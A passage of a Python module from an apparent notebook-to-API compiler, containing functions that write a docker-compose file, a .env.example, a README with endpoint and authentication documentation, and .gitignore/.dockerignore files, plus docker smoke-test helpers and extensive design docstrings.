        "      start_period: ${NOTEBOOK_API_HEALTHCHECK_START_PERIOD:-5s}\n"
        "      retries: 3\n"
        "    environment:\n"
        "      - PORT=${PORT:-8000}\n"
        f"{environment_lines}\n"
        f"{notebook_lines}"
        f"{volume_lines}"
    )


def generate_docker_compose(
    output_path="generated/docker-compose.yml",
    package_name="generated",
    env_vars=None,
    notebook_env_vars=None,
    announce=True,
):
    """Write a docker-compose.yml for the compiled app at `output_path`,
    alongside the Dockerfile/.dockerignore generate_dockerfile/
    generate_dockerignore already write there on every compile -- see
    docker_compose_content's own docstring above for why this exists and
    what it contains.
    """
    with open(output_path, "w", encoding="utf-8") as f:
        f.write(docker_compose_content(package_name, env_vars, notebook_env_vars))

    if announce:
        print(f"docker-compose.yml generated at: {output_path}")


def env_example_content(env_vars=None, notebook_env_vars=None):
    """The exact .env.example text generate_env_example (below) writes to
    disk, as a pure string -- no filesystem access at all. See
    dockerfile_content's own docstring above for why this split exists.

    GET /api/env-vars-preview (backend/routes/upload.py) already answers
    "what environment variables does a compiled app read, and what do
    they default to" -- but only as structured JSON. An operator actually
    standing up a deployment (`docker compose up`, a Kubernetes Secret/
    ConfigMap, a plain systemd EnvironmentFile) still had to transcribe
    that JSON into a real env file by hand, one variable at a time, with
    nothing to catch a typo'd name or a stale default the moment either
    drifted from what the compiled app would actually read -- the exact
    "computed but never actually handed over as a ready-to-use artifact"
    gap docker_compose_content's own docstring already closed for
    docker-compose.yml itself.

    `env_vars` is GENERATED_APP_ENV_VARS (backend/generator/
    api_generator.py) -- the same list docker_compose_content already
    takes (see its own docstring for why it's passed in rather than
    imported directly here, to avoid a circular import) -- so a value
    here can never drift from what docker-compose.yml's own
    "environment:" section, or GET /api/env-vars-preview, already report
    for the same variable.

    Each entry becomes a wrapped "# <description>" comment followed by
    "NAME=default" -- a real, valid env file on its own (every value is
    already the same default the compiled app itself falls back to), not
    a placeholder that must be filled in before it works, so `cp
    .env.example .env` alone already reproduces the compiled app's own
    unconfigured behavior; only a value an operator actually wants to
    override needs editing.

    "PORT" (deliberately excluded from GENERATED_APP_ENV_VARS itself --
    see GET /api/env-vars-preview's own docstring: it's read by the
    Dockerfile's own CMD/HEALTHCHECK and docker-compose.yml's own "ports"
    mapping, never by the compiled app) gets the identical unconditional
    inclusion docker_compose_content's own "environment:" section already
    gives it, for the same reason: a `docker compose up` deployment
    commonly wants to override the host-side port without touching the
    generated docker-compose.yml itself.
    """
    from backend.generator import security_profile

    env_vars = security_profile.apply(env_vars) if env_vars else env_vars
    env_vars = env_vars or []

    lines = [
        "# Copy this file to .env and override any value below -- every",
        "# one already matches the same default the compiled app (or, for",
        "# PORT, docker-compose.yml/the Dockerfile) itself falls back to,",
        "# so this file alone already reproduces the unconfigured behavior.",
        "# The exceptions are NOTEBOOK_API_KEY and NOTEBOOK_API_ALLOWED_ORIGINS: they are",
        "# left unset because docker-compose.yml refuses to start without values you chose.",
        "#",
        "# docker compose reads .env by itself. uvicorn does not: to use it when",
        "# running locally, load it into your shell first: set -a; . .env; set +a",
        "",
        "# Host:container port docker-compose.yml's own \"ports\"/",
        "# \"environment\" sections map, and the Dockerfile's own CMD/",
        "# HEALTHCHECK read -- not read by the compiled app itself.",
        "PORT=8000",
        "",
        "# Address docker compose publishes the port on (read by docker-compose.yml only). The",
        "# default keeps the app reachable from this machine only; use 0.0.0.0 with your own",
        "# NOTEBOOK_API_KEY to serve other machines.",
        "# NOTEBOOK_API_BIND_ADDRESS=127.0.0.1",
        "",
        "# Whether docker compose mounts the container's root filesystem read-only (read by",
        "# docker-compose.yml only). Set false if the notebook writes outside /data and /tmp.",
        "# NOTEBOOK_API_READ_ONLY_ROOTFS=true",
        "",
        "# Resource limits docker compose puts on the container (read by docker-compose.yml only):",
        "# memory (same as kubernetes.yaml's 1Gi limit), CPUs and processes. Raise them for heavier",
        "# notebooks; a notebook that hits the memory limit is killed and restarted.",
        "# NOTEBOOK_API_MEMORY_LIMIT=1g",
        "# NOTEBOOK_API_CPU_LIMIT=2",
        "# NOTEBOOK_API_PIDS_LIMIT=256",
        "",
        "# Log rotation docker compose configures for the container (read by docker-compose.yml only):",
        "# the size at which a log file is rotated and how many files are kept.",
        "# NOTEBOOK_API_LOG_MAX_SIZE=10m",
        "# NOTEBOOK_API_LOG_MAX_FILE=3",
        "",
        "# How long docker compose waits for the app to start before failed health checks count",
        "# (read by docker-compose.yml only). Raise it when the notebook loads a large model at",
        "# import: the server is not listening until that finishes.",
        "# NOTEBOOK_API_HEALTHCHECK_START_PERIOD=5s",
        "",
    ]

    for entry in env_vars:

        for description_line in textwrap.wrap(entry["description"], width=76):
            lines.append(f"# {description_line}")

        if entry["name"] == "NOTEBOOK_API_PUBLIC_URL" and entry["default"] == "http://localhost:8000":
            # Left commented out: set here it would pin port 8000 and defeat
            # docker-compose.yml deriving the URL from PORT.
            lines.append("# Unset, docker-compose.yml derives this from PORT above.")
            lines.append(f"# {entry['name']}={entry['default']}")
        elif entry["name"] == "NOTEBOOK_API_ALLOWED_ORIGINS":
            lines.append("# REQUIRED by docker compose: uncomment and set, e.g. https://app.example.com.")
            lines.append(f"# {entry['name']}=")
        elif entry["name"] == "NOTEBOOK_API_KEY":
            # Left commented out with no value: docker-compose.yml will not
            # start without a real key, and a usable placeholder would be a
            # public credential. (Unset also keeps `. .env` local runs working.)
            lines.append("# REQUIRED by docker compose: uncomment and set, e.g. `openssl rand -hex 32`.")
            lines.append(f"# {entry['name']}=")
        else:
            lines.append(f"{entry['name']}={entry['default']}")
        lines.append("")

    if notebook_env_vars:
        lines.append("# Read by the notebook itself (os.environ / os.getenv). A value")
        lines.append("# marked required must be filled in: the notebook has no fallback.")
        for entry in notebook_env_vars:
            if entry["required"]:
                lines.append("# required")
                lines.append(f"{entry['name']}=")
            else:
                lines.append(f"# {entry['name']}=")
        lines.append("")

    return "\n".join(lines).rstrip("\n") + "\n"


def generate_env_example(
    output_path="generated/.env.example", env_vars=None, notebook_env_vars=None,
    announce=True,
):
    """Write a .env.example for the compiled app at `output_path`,
    alongside the Dockerfile/.dockerignore/docker-compose.yml
    generate_dockerfile/generate_dockerignore/generate_docker_compose
    already write there on every compile -- see env_example_content's own
    docstring above for why this exists and what it contains.
    """
    with open(output_path, "w", encoding="utf-8") as f:
        f.write(env_example_content(env_vars, notebook_env_vars))

    if announce:
        print(f".env.example generated at: {output_path}")


def readme_content(
    package_name="generated", functions=None, env_vars=None,
    background_overrides=None, deprecated_overrides=None,
    timeout_overrides=None, rate_limit_overrides=None, cache_overrides=None,
    tag_overrides=None, notebook_env_vars=None,
):
    """The exact README.md text generate_readme (below) writes to disk,
    as a pure string -- no filesystem access at all. See
    dockerfile_content's own docstring above for why this split exists.

    Before this, a real compile wrote app.py, requirements.txt, a
    Dockerfile/.dockerignore/docker-compose.yml/.env.example, and
    optionally an OpenAPI export and SDK clients -- but nothing that told
    a human what any of it actually was. An operator who downloads GET
    /api/download's zip, or clones a deploy target's repo, had no single
    file saying which endpoints this specific compile exposes, that every
    one of them needs an X-API-Key header, or even the one command
    (`docker compose up --build`) that actually runs the thing they just
    got -- only /docs (which needs the app already running), the raw
    Dockerfile/docker-compose.yml (accurate, but not written to be read),
    and whatever the notebook author's own commit message happened to say
    elsewhere.

    Confirmed exploitable -- as a documentation bug, not a code one, but
    a real one nonetheless -- in the original version of this text: it
    claimed "every built-in [route] -- /health, /ready, /info, /config,
    /metrics, /uptime, /auth/status, /auth/info, /auth/validate, /tasks,
    /tasks/{{task_id}}) requires an X-API-Key header", but
    RESERVED_INFRASTRUCTURE_NAMES' own generated code (api_generator.py)
    shows eight of those eleven -- every one except /auth/validate and
    the /tasks routes -- are `def health_check():`/`def metrics():`/...
    with no `Depends(verify_api_key)` parameter at all, deliberately: a
    load balancer, a Kubernetes liveness/readiness probe, and a
    Prometheus scraper (see GET /metrics/prometheus, added since this
    text was first written) all need to reach these with no credential
    of their own. An operator reading this file had no way to know that
    short of testing each route by hand or reading api_generator.py's
    own source -- and worse, a false "this needs an API key" belief about
    an already-public route is the kind of mistake that leads to
    "protecting" it with something else redundant, or never noticing it
    was reachable without one at all. Split into two explicit lists
    below instead, so this file can never again claim a status a real
    request to that route wouldn't actually get.

    A second, identical-class documentation bug, also confirmed against
    the real generated code rather than assumed: the explicit `/tasks/...`
    route list above never named `/tasks/{{task_id}}/redeliver-webhook`
    (added several commits after this file was first written -- see
    redeliver_task_webhook, api_generator.py) at all, and every
    background function's own bullet below only ever mentioned polling
    `GET /tasks/{{task_id}}`, never that `?callback_url=` webhook delivery
    (with HMAC signing via `NOTEBOOK_API_WEBHOOK_SECRET`, and manual
    redelivery via that same route) was ever an option -- an operator who
    reads only this file, the one artifact this tool ships specifically
    to explain what a compiled app actually does, had no way to learn
    either capability exists short of reading api_generator.py's own
    source, the identical "had no way to know" failure this docstring's
    own first documentation-bug fix already names.

    A third, identical-class documentation bug: the explicit `/tasks/...`
    route list above still never named `/tasks/{{task_id}}/retry` (added
    several commits after the second documentation-bug fix above -- see
    retry_task, api_generator.py), and every background function's own
    bullet below still only ever mentioned `redeliver-webhook` as the
    manual recourse, never that `retry` -- which actually re-executes the
    underlying function with its original inputs, rather than merely
    resending an already-recorded outcome -- exists at all. The same
    operator this docstring's own first fix already worried about had no
    way to learn this capability exists either, short of reading
    api_generator.py's own source directly.

    A fourth, identical-class documentation bug: the "deliberately do
    **not**" list below -- built specifically by this docstring's own
    first fix above to be the authoritative, split-out answer to "which
    built-in routes need no X-API-Key" -- never named `GET /` at all,
    even though it's generated (api_generator.py, "# Public
    infrastructure endpoints") as a plain `def root():` with no
    `Depends(verify_api_key)` parameter, the identical unauthenticated
    shape as every other route already in this same list, and "root" is
    itself grouped alongside "health_check"/"readiness_check"/
    "auth_status"/"auth_info" in RESERVED_INFRASTRUCTURE_NAMES
    (api_generator.py). An operator reading only this file -- again, the
    one artifact this tool ships specifically so nobody has to read
    api_generator.py's own source for exactly this question -- had no
    way to tell `/` apart from a real notebook-defined `POST /{{name}}`
    endpoint (every one of which genuinely does require a key), the same
    "no way to know" failure this docstring's own first fix already
    exists to prevent.

    `functions` is the same list generate_fastapi_code (api_generator.py)
    itself compiles into endpoints -- each already carrying "name".
    `background_overrides` is _extract_background_overrides's own result
    (backend/compiler.py); together with `functions`, resolve_is_background
    (api_generator.py) is called with the identical arguments generate_
    fastapi_code itself uses, so the "(background task)" markers below can
    never drift from what the compiled app.py this README ships alongside
    actually does -- the same "can't drift from the real thing" guarantee
    docker_compose_content's own "environment:" section already gives
    GENERATED_APP_ENV_VARS.

    `env_vars` is GENERATED_APP_ENV_VARS itself, passed in (not imported
    directly here) for the identical circular-import reason
    docker_compose_content/env_example_content's own docstrings already
    give: api_generator.py has no reason to import this module back.

    `deprecated_overrides` is _extract_deprecated_functions's own
    {name: reason_or_None} result (backend/compiler.py); together with
    `functions`, resolve_deprecation (api_generator.py) decides which
    endpoint bullets below get a "-- **Deprecated.**" marker (with its
    own reason, when given). Before this, a "# notebook-to-api:
    deprecated" directive already reached the real compiled endpoint's
    own OpenAPI "deprecated": true, a runtime warning from either
    generated SDK client, and even generate_curl_commands/generate_
    postman_collection's own preview output -- but this file, the one
    artifact this tool ships specifically so an operator doesn't have to
    read api_generator.py's own source, said nothing about it at all: an
    operator reading only the README a real compile just produced had no
    way to learn any of its endpoints were already deprecated.
    """
    functions = functions or []
    env_vars = env_vars or []

    endpoint_lines = []
    endpoint_tags = []

    for func in sorted(functions, key=lambda f: f["name"]):

        is_background = resolve_is_background(func["name"], background_overrides)

        suffix = (
            " -- enqueues a background task; poll `GET /tasks/{task_id}` "
            "for the result, or pass `?callback_url=` to have it POSTed "
            "there instead once the task finishes (signed if "
            "`NOTEBOOK_API_WEBHOOK_SECRET` is set -- see Configuration "
            "below); if that delivery fails, `POST "
            "/tasks/{task_id}/redeliver-webhook` retries it manually; if "
            "the task itself failed, `POST /tasks/{task_id}/retry` "
            "re-runs it with its original inputs"
            if is_background else ""
        )

        is_deprecated, deprecation_reason = resolve_deprecation(
            func["name"], deprecated_overrides
        )

        if is_deprecated:
            suffix += " -- **Deprecated.**" + (
                f" {deprecation_reason}" if deprecation_reason else ""
            )

        # `timeout_overrides` (optional) is _extract_timeout_overrides' own
        # {function_name: seconds} -- only meaningful on a synchronous
        # endpoint (the directive is ignored on a background one, see
        # inspect_notebook_data's "ignored_timeout_directives").
        endpoint_timeout = (timeout_overrides or {}).get(func["name"])
        if endpoint_timeout is not None and is_background:
            suffix += (
                f" -- its task fails if it runs longer than {endpoint_timeout}s"
                if endpoint_timeout
                else " -- exempt from `NOTEBOOK_API_TASK_EXECUTION_TIMEOUT_SECONDS`"
            )
        elif endpoint_timeout is not None:
            suffix += (
                f" -- answers `504` if it runs longer than {endpoint_timeout}s"
                if endpoint_timeout
                else " -- exempt from `NOTEBOOK_API_REQUEST_TIMEOUT_SECONDS`"
            )

        # "# notebook-to-api: rate-limit N" applies to both kinds of
        # endpoint; "cache N" only to a synchronous one (the generated
        # background endpoint never consults the response cache).
        endpoint_rate_limit = (rate_limit_overrides or {}).get(func["name"])
        if endpoint_rate_limit:
            suffix += (
                f" -- limited to {endpoint_rate_limit} calls per minute per "
                "API key (`429` with `Retry-After` beyond that)"
            )
        endpoint_cache_ttl = (cache_overrides or {}).get(func["name"])
        if endpoint_cache_ttl and not is_background:
            suffix += (
                f" -- identical requests are answered from a {endpoint_cache_ttl}s "
                "response cache (`X-Cache: HIT`; send `Cache-Control: no-cache` "
                "to force a fresh call)"
            )

        endpoint_lines.append(f"- `POST /{func['name']}`{suffix}")
        endpoint_tags.append(resolve_endpoint_tag(func["name"], tag_overrides))

    # Only when something is actually deprecated: how the compiled app
    # itself signals and manages that at runtime (response headers, GET
    # /deprecations, the NOTEBOOK_API_REJECT_DEPRECATED brownout, and the
    # CLI's own removal gates) -- none of which the per-endpoint
    # "**Deprecated.**" marker above says anything about, so an operator
    # reading only this file had no way to learn any of it existed.
    deprecated_functions = []
    for func in sorted(functions, key=lambda f: f["name"]):
        is_deprecated, reason = resolve_deprecation(
            func["name"], deprecated_overrides
        )
        if is_deprecated:
            deprecated_functions.append((func["name"], reason))

    deprecations_section = ""
    if deprecated_functions:
        sunset_lines = [
            f"- `POST /{name}` -- removal scheduled for "
            f"{_deprecation_sunset_date(reason)}"
            for name, reason in deprecated_functions
            if _deprecation_sunset_date(reason)
        ]
        sunset_block = (
            "\n\nScheduled removals (each also sent as a `Sunset` header):"
            "\n\n" + "\n".join(sunset_lines)
            if sunset_lines else ""
        )
        deprecations_section = f"""
## Deprecations

{len(deprecated_functions)} endpoint(s) above are deprecated. Every \
response from one carries a `Deprecation: true` header, plus \
`X-Deprecation-Reason` when a reason was given and an RFC 8594 `Sunset` \
header when that reason names a date (`sunset: YYYY-MM-DD`).{sunset_block}

- `GET /deprecations` (no `X-API-Key` needed) lists each deprecated \
endpoint with its reason, sunset date, and how many times it has been \
called since the app started -- also reported by `/metrics` and \
`/metrics/prometheus`.
- Set `NOTEBOOK_API_REJECT_DEPRECATED=true` to make them answer \
`410 Gone` without running the notebook function -- a reversible \
brownout to find remaining callers before removing them for real.
- `notebook-to-api app-deprecations --fail-if-called` (or \
`--fail-if-past-sunset`) exits non-zero while one is still being called \
(or is still served past its sunset date) -- a pre-removal CI gate.
"""

    # Grouped under the same OpenAPI tags Swagger UI groups them by (a
    # "# notebook-to-api: tag" directive, else the name-based guess) --
    # only once there is more than one tag; a single group stays a plain
    # list, exactly as before.
    if len(set(endpoint_tags)) > 1:
        groups: dict[Any, Any] = {}
        for tag, line in zip(endpoint_tags, endpoint_lines):
            groups.setdefault(tag, []).append(line)
        endpoints_section = "\n\n".join(
            f"#### {tag}\n\n" + "\n".join(groups[tag]) for tag in sorted(groups)
        )
    else:
        endpoints_section = (
            "\n".join(endpoint_lines)
            if endpoint_lines
            else "_This notebook doesn't expose any functions yet._"
        )

    # Variables the notebook's own code reads (see _find_notebook_env_vars):
    # a required one has no fallback, so the app fails on startup with a bare
    # KeyError until it is set -- which nothing in this README said.
    notebook_env_section = ""
    if notebook_env_vars:
        entries = "\n".join(
            f"- `{entry['name']}`" + (" (**required**)" if entry["required"] else " (optional)")
            for entry in notebook_env_vars
        )
        notebook_env_section = (
            "## Environment variables the notebook reads\n\n"
            "Set these where the app runs (in `.env`, your shell, or the "
            "Kubernetes Secret). A required one has no fallback in the "
            "notebook: the app fails on startup until it is set.\n\n"
            f"{entries}\n\n"
        )

    # A ready-to-run request for the first synchronous endpoint: the endpoint
    # list above only names routes, so nothing said what to send (the JSON body
    # shape, the X-API-Key header) or which response shape comes back.
    try_it_section = ""
    for func in sorted(functions, key=lambda f: f["name"]):
        if resolve_is_background(func["name"], background_overrides):
            continue
        # An example value json can't encode (a bytes default, a set) must
        # never fail the whole compile: fall back to its text form.
        payload = json.dumps(func.get("example_payload", {}), default=str)
        try_it_section = (
            "## Calling an endpoint\n\n"
            "With the app running (default port 8000), send the function's "
            "arguments as a JSON body; the return value comes back under "
            '`"result"`. The request authenticates with the same '
            "`NOTEBOOK_API_KEY` you set before starting it (in `.env` for "
            "`docker compose`, see `.env.example`; in the Secret for "
            "Kubernetes). Export it in this shell first, for example "
            "`set -a; . ./.env; set +a`:\n\n"
            "```bash\n"
            f"curl -X POST http://localhost:8000/{func['name']} \\\n"
            '  -H "X-API-Key: ${NOTEBOOK_API_KEY:?set NOTEBOOK_API_KEY first}" \\\n'
            "  -H 'Content-Type: application/json' \\\n"
            f"  -d {shlex.quote(payload)}\n"
            "```\n\n"
            "`notebook-to-api export-curl` prints one such command per "
            "endpoint.\n\n"
        )
        break

    env_var_lines = "\n".join(
        f"- `{entry['name']}` (default: `{entry['default']}`) -- "
        f"{entry['description']}"
        for entry in env_vars
    )

    from backend.generator.kubernetes_generator import _k8s_resource_name  # avoids a circular import
    image_tag = default_image_tag(package_name).rsplit(":", 1)[0] + ":unreleased"  # what kubernetes.yaml references
    k8s_name = _k8s_resource_name(package_name)

    return f"""\
# {package_name}

Generated by Notebook-to-API from a Jupyter notebook -- do not edit \
`app.py` or `runtime/notebook_module.py` directly, they're overwritten \
on every recompile. Edit the source notebook instead.

## Endpoints

Every endpoint below requires an `X-API-Key` header. See Authentication \
below.

So do these built-in ones: `/auth/validate`, `/tasks`, and every other \
`/tasks/...` route (`/tasks/{{task_id}}`, `/tasks/{{task_id}}/redeliver-webhook`, \
`/tasks/{{task_id}}/retry`, `/tasks/completed`, `/tasks/failed`, \
`/tasks/cleanup`, `/tasks/reset`), `DELETE /cache` and \
`POST /deprecations/reset`.

These built-in ones deliberately do **not** -- so a load balancer, a \
Kubernetes liveness/readiness probe, or a Prometheus scraper can reach \
them with no credential of its own: `/`, `/health`, `/ready`, `/info`, \
`/config`, `/metrics`, `/metrics/prometheus`, `/uptime`, \
`/deprecations`, `/auth/status`, `/auth/info`.

{endpoints_section}
{deprecations_section}
Interactive docs are served at `/docs` (Swagger UI) and `/redoc`, unless \
`NOTEBOOK_API_DISABLE_DOCS=true`.

{try_it_section}## Running locally

Run these from the directory that *contains* `{package_name}/` -- the app is \
imported as the `{package_name}` package, so `uvicorn` can't find it from \
inside the folder this README is in:

```bash
cd ..
pip install -r {package_name}/requirements.txt
uvicorn {package_name}.app:app --reload --reload-dir {package_name}
```

`docker compose` reads a `.env` file by itself, but `uvicorn` does not -- settings \
copied from `.env.example` into `.env` are ignored when running locally (the \
public default API key stays active) unless you load the file into your shell \
before starting `uvicorn` (same directory as above):

```bash
cp {package_name}/.env.example {package_name}/.env  # skip if you already have one
# in .env, uncomment and set NOTEBOOK_API_KEY and NOTEBOOK_API_ALLOWED_ORIGINS
set -a; . {package_name}/.env; set +a
```

Or with Docker, from inside `{package_name}/` -- `docker-compose.yml` lives \
there, not in the directory above:

```bash
cd {package_name}  # skip if you are already inside it
docker compose up --build
```

The container is limited to 1 GB of memory, 2 CPUs and 256 processes; set \
`NOTEBOOK_API_MEMORY_LIMIT`, `NOTEBOOK_API_CPU_LIMIT` or `NOTEBOOK_API_PIDS_LIMIT` in `.env` (container logs are rotated at `NOTEBOOK_API_LOG_MAX_SIZE` (10m), keeping `NOTEBOOK_API_LOG_MAX_FILE` (3) files) \
to change them (read by docker compose only, not by the app).

## Deploying to Kubernetes

`kubernetes.yaml` (a Deployment and a Service) lives next to this README. Run \
these from inside `{package_name}/`. The manifest's image is `{image_tag}`, so \
build it and make it available to your cluster (load it into a local cluster, \
or push it to a registry and edit `image:` in `kubernetes.yaml`):

```bash
docker build -t {image_tag} .
kubectl create secret generic {k8s_name}-secrets \\
  --from-literal=NOTEBOOK_API_KEY="$(openssl rand -hex 32)"
kubectl apply -f kubernetes.yaml
```

The Secret must exist before the Deployment starts; the comment at the top of \
`kubernetes.yaml` lists any extra keys the notebook itself reads.

## Authentication

Every request must carry an `X-API-Key` header matching one of the keys \
in `NOTEBOOK_API_KEY` (comma-separated to support zero-downtime \
rotation). `docker compose up` will not start until you set it (for \
example in `.env`: `NOTEBOOK_API_KEY=$(openssl rand -hex 32)`).

## Responses and errors

A successful call returns `200` with `{{"result": ...}}` (a background endpoint returns \
`{{"task_id": ..., "status": "processing"}}`; poll `GET /tasks/<task_id>`). \
Every failure body is FastAPI's `{{"detail": ...}}` body:

| Status | Meaning |
| --- | --- |
| `401` | `X-API-Key` missing or wrong. |
| `422` | The request body does not match the endpoint's types (`detail` lists each field). |
| `500` | The notebook function raised, ran out of memory, or returned a result over the size limit; `detail` names the function and the error. |
| `503` | On `GET /ready` only: the notebook could not be imported, so every endpoint would fail. |

`GET /health` only says the process is alive. Check with `GET /ready` that \
the notebook imported and calls can run: it answers `503` with \
`"reason": "notebook_import_failed"` and the error when they cannot.

{notebook_env_section}## Configuration

Every setting below is a real default this app already falls back to; \
see `.env.example` for a ready-to-copy file. The exceptions in \
`docker-compose.yml` are `NOTEBOOK_API_KEY` and `NOTEBOOK_API_ALLOWED_ORIGINS`, \
which have no default there and must be set.

{env_var_lines}
"""


def generate_readme(
    output_path="generated/README.md", package_name="generated",
    functions=None, env_vars=None, background_overrides=None,
    deprecated_overrides=None, timeout_overrides=None,
    rate_limit_overrides=None, cache_overrides=None, tag_overrides=None,
    notebook_env_vars=None,
    announce=True,
):
    """Write a README.md for the compiled app at `output_path`, alongside
    the Dockerfile/.dockerignore/docker-compose.yml/.env.example
    generate_dockerfile/generate_dockerignore/generate_docker_compose/
    generate_env_example already write there on every compile -- see
    readme_content's own docstring above for why this exists and what it
    contains.
    """
    with open(output_path, "w", encoding="utf-8") as f:
        f.write(
            readme_content(
                package_name, functions, env_vars, background_overrides,
                deprecated_overrides, timeout_overrides,
                rate_limit_overrides, cache_overrides, tag_overrides,
                notebook_env_vars,
            )
        )

    if announce:
        print(f"README.md generated at: {output_path}")


def gitignore_content():
    """The .gitignore text generate_gitignore writes: keeps the real `.env`
    an operator creates via the documented "cp .env.example .env" workflow
    (holding NOTEBOOK_API_KEY / NOTEBOOK_API_WEBHOOK_SECRET) out of version
    control when the generated project is committed.
    """

    return """\
.env
.env.local
.env.*.local
!.env.example
__pycache__/
*.py[cod]
.pytest_cache/
.venv/
venv/
"""


def generate_gitignore(output_path="generated/.gitignore"):
    """Write a .gitignore next to the generated app, unless one exists
    already: `--output .` inside a user's own repository must never replace
    their ignore rules. Returns True when a file was written."""

    if os.path.exists(output_path):
        return False
    with open(output_path, "w", encoding="utf-8") as f:
        f.write(gitignore_content())
    return True


def dockerignore_content():
    """The exact .dockerignore text generate_dockerignore (below) writes
    to disk, as a pure string -- no filesystem access at all. See
    dockerfile_content's own docstring above for why this split exists.
    """

    return """\
.git/
.gitignore
__pycache__/
*.py[cod]
.pytest_cache/
.venv/
venv/
env/
*.ipynb
.ipynb_checkpoints/
.compile_metadata.json
.compile-backups/
Dockerfile
.dockerignore
docker-compose.yml
kubernetes.yaml
.env.example
.env
.env.local
.env.*.local
.env.*
README.md
openapi.json
openapi.yaml
sdk/
.compile_metadata.json
.compile-backups/
"""


def generate_dockerignore(output_path="generated/.dockerignore", announce=True):
    """Without this, `COPY . {package_name}/` in the generated Dockerfile
    picks up .git, __pycache__, local venvs, notebooks, and other
    unrelated files from the build context into the image -- bloating it
    and, for .git in particular, potentially leaking history that was
    never meant to ship.

    openapi.json/openapi.yaml/sdk/ are also excluded: POST
    /api/export-openapi, POST /api/export-sdk, and the CLI's
    export-openapi/export-sdk commands (by default) all write these
    straight into this same output directory, alongside the compiled app
    -- but the running app never reads any of them at runtime (it builds
    its own OpenAPI schema live via custom_openapi() in api_generator.py,
    not from a file on disk). Left unexcluded, a `deploy`/`docker build`
    run any time after an export had happened baked these purely
    client-facing artifacts into the served image for no runtime benefit,
    the exact kind of build-context noise this .dockerignore already
    exists to keep out.

    .env.example (see env_example_content above) and kubernetes.yaml (see
    kubernetes_manifest_content, backend/generator/kubernetes_generator.py)
    are excluded for the same reason Dockerfile/.dockerignore/
    docker-compose.yml already are: each exists purely to hand an operator
    a ready-to-use deployment artifact -- a template to copy to their own
    `.env`, or a manifest to `kubectl apply` -- never read by the running
    app itself.

    README.md (see readme_content above) is excluded for the identical
    reason: purely documentation for a human looking at the compiled
    output directory or a downloaded bundle, never read by the running
    app itself.

    .compile_metadata.json (the literal filename write_compile_metadata
    uses -- see COMPILE_METADATA_FILENAME in backend/compiler.py, which
    this can't import without a circular import, since compiler.py already
    imports this module) is excluded for a sharper reason than build-context
    noise: it's dashboard-internal bookkeeping (read only by
    list_notebooks/_currently_compiled_notebook_metadata in
    routes/upload.py), never by the running app, and its "source_notebook"
    field is the source notebook's *absolute filesystem path on the
    compiling server*. Left unexcluded, every `deploy`/`docker build`
    baked that server-side path straight into the shipped image.

    .env/.env.local/.env.*.local (added alongside this same docstring's
    original feature, not a separate change) close a real secrets-leak
    gap this .dockerignore had from the start: docker_compose_content's
    own docstring above already tells an operator to override any
    NOTEBOOK_API_* default for a real deployment via "a `.env` file
    alongside this one" (the same "cp .env.example .env" workflow
    env_example_content's own docstring documents), but nothing here ever
    excluded the real `.env` that workflow produces -- only the template
    `.env.example` was. An operator who followed that documented workflow
    (a real NOTEBOOK_API_KEY/NOTEBOOK_API_WEBHOOK_SECRET in `generated/
    .env`) and then ran `docker build .` from this same directory had
    `COPY . {package_name}/` pick that file straight up into an image
    layer -- recoverable via `docker history`/`docker save` even after a
    later layer removes it, the exact secrets-baked-into-an-image-layer
    class this .dockerignore already exists to prevent for every other
    file here. `.env.local`/`.env.*.local` (the Vite/Next.js convention
    for a per-machine override on top of `.env` itself) are excluded for
    the identical reason, on the chance an operator reaches for that
    naming instead. `.env.*` additionally covers the per-environment
    files (`.env.production`, `.env.staging`, ...) that neither of the
    two more specific patterns above matches.
    """
    with open(output_path, "w", encoding="utf-8") as f:
        f.write(dockerignore_content())

    if announce:
        print(f".dockerignore generated at: {output_path}")


def smoke_test_run_command(tag):
    """`docker run` argument list for the throwaway container the deploy smoke tests start.

    It mirrors the restrictions of the generated compose file (read-only root filesystem, writable
    /tmp, no capabilities, no privilege escalation, a process cap), so a startup that only works as
    root or with a writable filesystem fails the smoke test instead of the deployment. The public
    default key is allowed because the container is published on loopback only. No --rm: a crashed
    container must stay inspectable so its logs can be reported."""
    return [
        "docker", "run", "-d", "-p", "127.0.0.1::8000",
        "--read-only", "--tmpfs", "/tmp", "--cap-drop", "ALL",
        "--security-opt", "no-new-privileges:true", "--pids-limit", "256",
        "-e", "NOTEBOOK_API_ALLOW_DEFAULT_KEY=true",
        # The image requires explicit CORS origins; the throwaway container is published on loopback only.
        "-e", "NOTEBOOK_API_ALLOWED_ORIGINS=http://127.0.0.1", tag,
    ]


def smoke_test_readiness_failure(host_port, get):
    """After /health answered 200, ask the container's own /ready whether the notebook imported: /health is
    liveness only, so an image whose notebook cannot be imported (a dependency the image lacks, a failing
    top-level statement) answers /health and then fails every endpoint. `get(url)` performs the request.
    Returns the failure detail, or None when the container is ready or does not report readiness."""
    try:
        reply = get(f"http://{host_port}/ready")
        body = reply.json() if reply.status_code == 503 else {}
    except Exception:  # noqa: BLE001 - readiness beyond the import verdict is advisory
        return None
    if not isinstance(body, dict) or body.get("reason") != "notebook_import_failed":
        return None
    err = body.get("import_error") or {}
    where = f" at {err['location']}" if err.get("location") else ""
    return (f"The container answers /health but the notebook cannot be imported inside it "
            f"({err.get('category', 'error')}): {err.get('error_type', 'Error')}: {err.get('message', '')}{where}. "
            "Every endpoint would fail and /ready reports not_ready.")
